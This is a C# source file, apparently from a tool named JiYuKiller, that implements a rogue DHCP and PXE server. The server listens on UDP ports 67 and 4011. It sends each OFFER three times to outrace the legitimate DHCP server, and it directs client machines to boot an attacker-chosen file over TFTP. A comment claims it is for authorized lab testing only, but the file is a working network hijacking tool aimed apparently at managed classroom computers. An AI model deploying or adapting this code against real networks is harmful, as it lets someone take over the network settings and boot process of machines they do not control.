using System.Buffers.Binary;
using System.Net;
using System.Net.Sockets;
using System.Text;

namespace JiYuKiller.Core.Net;

/// <summary>DHCP/PXE 伪装服务器配置。</summary>
public sealed class DhcpSpoofOptions
{
    /// <summary>伪装的 DHCP 服务器地址（通常填本机内网 IP）。</summary>
    public string ServerIp { get; set; } = "192.168.1.2";
    /// <summary>下发的网关。</summary>
    public string Router { get; set; } = "192.168.1.1";
    /// <summary>下发的 DNS。</summary>
    public string Dns { get; set; } = "192.168.1.1";
    /// <summary>地址池起始（含）。</summary>
    public string PoolStart { get; set; } = "192.168.1.100";
    /// <summary>地址池结束（含）。</summary>
    public string PoolEnd { get; set; } = "192.168.1.200";
    /// <summary>租约秒数。</summary>
    public int LeaseSeconds { get; set; } = 600;
    /// <summary>PXE 引导服务器（TFTP 地址），一般与 ServerIp 相同。</summary>
    public string TftpServer { get; set; } = "192.168.1.2";
    /// <summary>引导文件名，例如 ipxe.efi / pxelinux.0 / undionly.kpxe。</summary>
    public string BootFile { get; set; } = "ipxe.efi";
    /// <summary>仅响应 PXE 客户端（proxyDHCP 模式），不带 3/6 路由选项，避免抢真实网关。</summary>
    public bool ProxyOnly { get; set; }
    /// <summary>竞速模式：收到 DISCOVER 立即回 OFFER，多次发送（抢在真 DHCP 之前）。</summary>
    public bool RaceMode { get; set; } = true;
}

/// <summary>
/// 局域网 DHCP 伪装 / PXE 引导服务器（仅用于授权机房网络测试）：
/// 监听 UDP 67（以及 4011 PXE 端口），对 DHCPDISCOVER 回 OFFER、REQUEST 回 ACK，
/// 并在 option 66/67 中指向自建 TFTP 与引导文件，使目标机从 PXE 拉起自定义引导。
/// </summary>
public sealed class DhcpSpoofer : IDisposable
{
    private readonly DhcpSpoofOptions _opt;
    private readonly CancellationTokenSource _cts = new();
    private UdpClient? _udp67;
    private UdpClient? _udp4011;
    private bool _disposed;

    public DhcpSpoofer(DhcpSpoofOptions? opt = null) => _opt = opt ?? new DhcpSpoofOptions();

    public event Action<string>? OnLog;
    public bool Running { get; private set; }

    public void Start()
    {
        if (Running) return;
        try
        {
            _udp67 = new UdpClient { EnableBroadcast = true };
            _udp67.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
            _udp67.Client.Bind(new IPEndPoint(IPAddress.Any, 67));
        }
        catch (Exception ex)
        {
            Log($"绑定 UDP 67 失败：{ex.Message}（需管理员权限，且不能与本机 DHCP 客户端占用冲突）");
            return;
        }

        try
        {
            _udp4011 = new UdpClient { EnableBroadcast = true };
            _udp4011.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
            _udp4011.Client.Bind(new IPEndPoint(IPAddress.Any, 4011));
        }
        catch { _udp4011 = null; }

        Running = true;
        _ = Task.Run(() => LoopAsync(_udp67, false));
        if (_udp4011 != null) _ = Task.Run(() => LoopAsync(_udp4011, true));
        Log($"DHCP 伪装已启动：服务器={_opt.ServerIp} 池={_opt.PoolStart}-{_opt.PoolEnd} 引导={_opt.BootFile}@{_opt.TftpServer} 模式={(_opt.ProxyOnly ? "proxyDHCP" : "完整 DHCP")}");
    }

    public void Stop()
    {
        Running = false;
        try { _cts.Cancel(); } catch { }
        _udp67?.Dispose(); _udp4011?.Dispose();
        _udp67 = null; _udp4011 = null;
    }

    private async Task LoopAsync(UdpClient udp, bool dhcpPxe)
    {
        while (!_cts.IsCancellationRequested)
        {
            UdpReceiveResult r;
            try { r = await udp.ReceiveAsync(_cts.Token).ConfigureAwait(false); }
            catch (OperationCanceledException) { break; }
            catch (ObjectDisposedException) { break; }
            catch (SocketException) { continue; }

            try { Handle(r.Buffer, r.RemoteEndPoint, udp, dhcpPxe); }
            catch (Exception ex) { Log($"处理数据包失败：{ex.Message}"); }
        }
    }

    private void Handle(byte[] pkt, IPEndPoint from, UdpClient udp, bool dhcpPxe)
    {
        if (pkt.Length < 240) return;
        if (pkt[0] != 1) return; // BOOTREQUEST
        if (BinaryPrimitives.ReadUInt32BigEndian(pkt.AsSpan(236, 4)) != 0x63825363) return;

        var opts = ParseOptions(pkt, 240);
        if (!opts.TryGetValue(53, out var msgTypeRaw) || msgTypeRaw.Length == 0) return;
        int msgType = msgTypeRaw[0];
        string mac = string.Join(":", pkt[28..34].Select(b => b.ToString("X2")));
        string requested = opts.TryGetValue(50, out var rq) && rq.Length == 4 ? new IPAddress(rq).ToString() : "";
        string vendor = opts.TryGetValue(60, out var vc) ? Encoding.ASCII.GetString(vc) : "";
        string ciaddr = new IPAddress(pkt[12..16]).ToString();

        // 只处理 DISCOVER(1) / REQUEST(3) / INFORM(8)
        if (msgType != 1 && msgType != 3 && msgType != 8) return;
        bool pxeClient = vendor.Contains("PXEClient", StringComparison.OrdinalIgnoreCase) || opts.ContainsKey(93);

        string ip = ChooseIp(mac);
        if (ip == "") { Log($"地址池已空，忽略 {mac}"); return; }

        byte[] reply = BuildReply(pkt, mac, ip, (byte)(msgType == 1 ? 2 : 5), requested, pxeClient, dhcpPxe);
        if (_opt.RaceMode && msgType == 1)
        {
            for (int i = 0; i < 3; i++) Send(udp, reply, from);
            Log($"竞速 OFFER → {mac} 分配 {ip} 引导={_opt.BootFile} (PXE={pxeClient})");
        }
        else
        {
            Send(udp, reply, from);
            Log($"{(msgType == 1 ? "OFFER" : msgType == 3 ? "ACK" : "INFORM-ACK")} → {mac} {ip} (CIADDR={ciaddr})");
        }
    }

    private void Send(UdpClient udp, byte[] data, IPEndPoint from)
    {
        try
        {
            var dst = new IPEndPoint(IPAddress.Broadcast, from.Port);
            udp.Send(data, data.Length, dst);
            if (from.Address.ToString() != "0.0.0.0") udp.Send(data, data.Length, from);
        }
        catch (Exception ex) { Log($"发送失败：{ex.Message}"); }
    }

    private string ChooseIp(string mac)
    {
        try
        {
            var start = IPAddress.Parse(_opt.PoolStart).GetAddressBytes();
            var end = IPAddress.Parse(_opt.PoolEnd).GetAddressBytes();
            uint s = BinaryPrimitives.ReadUInt32BigEndian(start);
            uint e = BinaryPrimitives.ReadUInt32BigEndian(end);
            if (e < s) return "";
            uint span = e - s + 1;
            uint h = 2166136261;
            foreach (char c in mac) { h ^= c; h *= 16777619; }
            uint v = s + (h % span);
            var b = new byte[4];
            BinaryPrimitives.WriteUInt32BigEndian(b, v);
            return new IPAddress(b).ToString();
        }
        catch { return ""; }
    }

    private byte[] BuildReply(byte[] req, string mac, string yiaddr, byte msgType, string requested, bool pxeClient, bool dhcpPxe)
    {
        var buf = new List<byte>(320);
        buf.Add(2);                                     // BOOTREPLY
        buf.Add(1);                                     // htype ethernet
        buf.Add(6);                                     // hlen
        buf.Add(0);                                     // hops
        buf.AddRange(req[4..8]);                        // xid
        buf.AddRange(new byte[4]);                      // secs + flags
        buf.AddRange(new byte[4]);                      // ciaddr（客户端已有 IP，全 0）
        buf.AddRange(IPAddress.Parse(yiaddr).GetAddressBytes());
        buf.AddRange(IPAddress.Parse(_opt.ServerIp).GetAddressBytes());
        buf.AddRange(new byte[4]);                      // giaddr
        buf.AddRange(req[28..44]);                      // chaddr(16)
        buf.AddRange(new byte[192]);                    // sname + file（选项里另给 66/67）
        buf.AddRange(new byte[] { 0x63, 0x82, 0x53, 0x63 });

        void Opt(byte code, params byte[] data)
        {
            buf.Add(code); buf.Add((byte)data.Length); buf.AddRange(data);
        }
        void IpOpt(byte code, string ip) => Opt(code, IPAddress.Parse(ip).GetAddressBytes());

        Opt(53, (byte)msgType);
        IpOpt(54, _opt.ServerIp);
        Opt(51, U32(_opt.LeaseSeconds));
        Opt(1, 255, 255, 255, 0);
        if (!_opt.ProxyOnly)
        {
            IpOpt(3, string.IsNullOrEmpty(_opt.Router) ? _opt.ServerIp : _opt.Router);
            IpOpt(6, string.IsNullOrEmpty(_opt.Dns) ? _opt.ServerIp : _opt.Dns);
        }
        Opt(28, IPAddress.Parse(_opt.ServerIp).GetAddressBytes());   // broadcast
        if (requested.Length > 0) IpOpt(50, requested);
        Opt(12, Encoding.ASCII.GetBytes("JiYuKiller-PXE"));

        if (pxeClient)
        {
            var boot = Encoding.ASCII.GetBytes(_opt.BootFile);
            Opt(66, Encoding.ASCII.GetBytes(_opt.TftpServer));        // TFTP server
            Opt(67, boot);                                            // bootfile name
            Opt(43, BuildPxeVendor(boot, dhcpPxe));                   // PXE 厂商扩展
            Opt(60, Encoding.ASCII.GetBytes("PXEClient"));
            if (dhcpPxe) Opt(54, IPAddress.Parse(_opt.ServerIp).GetAddressBytes());
        }
        else
        {
            Opt(66, Encoding.ASCII.GetBytes(_opt.TftpServer));
            Opt(67, Encoding.ASCII.GetBytes(_opt.BootFile));
        }

        buf.Add(255);
        if (buf.Count < 300) buf.AddRange(new byte[300 - buf.Count]);
        return buf.ToArray();
    }

    /// <summary>测试用：对给定 BOOTREQUEST 生成应答报文（不发送），便于离线校验选项。</summary>
    public byte[] BuildReplyForTest(byte[] request, bool pxeClient = true)
        => BuildReply(request, "", ChooseIp("00:11:22:33:44:55"), 2, "", pxeClient, false);

    /// <summary>测试用：构造一条标准 DHCPDISCOVER 报文（含 PXEClient 厂商类）。</summary>
    public static byte[] BuildDiscoverForTest(byte[] mac, string hostname = "PXE-TEST")
    {
        var pkt = new byte[300];
        pkt[0] = 1; pkt[1] = 1; pkt[2] = 6;
        pkt[4] = 0x12; pkt[5] = 0x34; pkt[6] = 0x56; pkt[7] = 0x78;
        for (int i = 0; i < 6; i++) pkt[28 + i] = mac[i];
        pkt[236] = 0x63; pkt[237] = 0x82; pkt[238] = 0x53; pkt[239] = 0x63;
        int off = 240;
        pkt[off++] = 53; pkt[off++] = 1; pkt[off++] = 1;                 // DHCPDISCOVER
        var vc = Encoding.ASCII.GetBytes("PXEClient:Arch:00007:UNDI:003000");
        pkt[off++] = 60; pkt[off++] = (byte)vc.Length; Array.Copy(vc, 0, pkt, off, vc.Length); off += vc.Length;
        pkt[off++] = 93; pkt[off++] = 2; pkt[off++] = 0; pkt[off++] = 7;  // client system arch
        var hn = Encoding.ASCII.GetBytes(hostname);
        pkt[off++] = 12; pkt[off++] = (byte)hn.Length; Array.Copy(hn, 0, pkt, off, hn.Length); off += hn.Length;
        pkt[off] = 255;
        return pkt;
    }

    private static byte[] BuildPxeVendor(byte[] bootFile, bool dhcpPxe)    {
        var l = new List<byte>();
        l.Add(6); l.Add(1); l.Add(0x08);                 // discovery control: 禁止 multicast/broadcast discovery
        l.Add(8); l.Add(10); l.Add(0); l.Add(0); l.Add(0);
        l.Add(0); l.Add(0); l.Add(0); l.Add(0); l.Add(0); l.Add(0); l.Add(0);
        l.Add(255);
        // 引导项：type=1(EFI) 或 0(PC BIOS)
        byte type = bootFile.Length > 0 && (bootFile[0] == 'i' || bootFile[0] == 'u' || bootFile[0] == 's') ? (byte)1 : (byte)0;
        l.Add(1); l.Add(type);
        int len = Math.Min(bootFile.Length, 127);
        l.Add((byte)len); l.AddRange(bootFile.Take(len));
        return l.ToArray();
    }

    private static byte[] U32(int v)
    {
        var b = new byte[4];
        BinaryPrimitives.WriteUInt32BigEndian(b, (uint)v);
        return b;
    }

    private static Dictionary<byte, byte[]> ParseOptions(byte[] pkt, int off)
    {
        var d = new Dictionary<byte, byte[]>();
        while (off < pkt.Length)
        {
            byte code = pkt[off++];
            if (code == 0) continue;
            if (code == 255) break;
            if (off >= pkt.Length) break;
            int len = pkt[off++];
            if (off + len > pkt.Length) break;
            d[code] = pkt[off..(off + len)];
            off += len;
        }
        return d;
    }

    private void Log(string m) => OnLog?.Invoke($"[DHCP] {m}");

    public void Dispose()
    {
        if (_disposed) return;
        _disposed = true;
        Stop();
    }
}
